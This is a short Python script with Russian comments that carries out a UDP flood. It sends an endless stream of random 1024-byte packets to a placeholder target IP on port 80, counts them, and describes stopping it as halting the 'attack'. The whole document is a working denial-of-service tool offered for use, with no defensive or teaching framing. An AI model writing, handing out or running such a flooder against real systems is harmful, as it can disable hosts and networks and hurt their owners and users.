import socket
import random
import os

# Настройки цели
target_ip = "IP_ВТОРОГО_КОМПЬЮТЕРА" # Замените на реальный IP
target_port = 80                   # Порт (80 обычно открыт в сетях)

# Создаем сокет (сетевое соединение)
# AF_INET - работаем с IPv4, SOCK_DGRAM - используем протокол UDP
client = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)

# Генерируем случайный пакет данных (1024 байта)
bytes = random._urandom(1024)

print(f"Начинаю отправку пакетов на {target_ip}...")

sent = 0
try:
    while True:
        # Отправляем пакет на указанный IP и порт
        client.sendto(bytes, (target_ip, target_port))
        sent += 1
        if sent % 1000 == 0:
            print(f"Отправлено {sent} пакетов...")
except KeyboardInterrupt:
    print("\nАтака остановлена пользователем.")
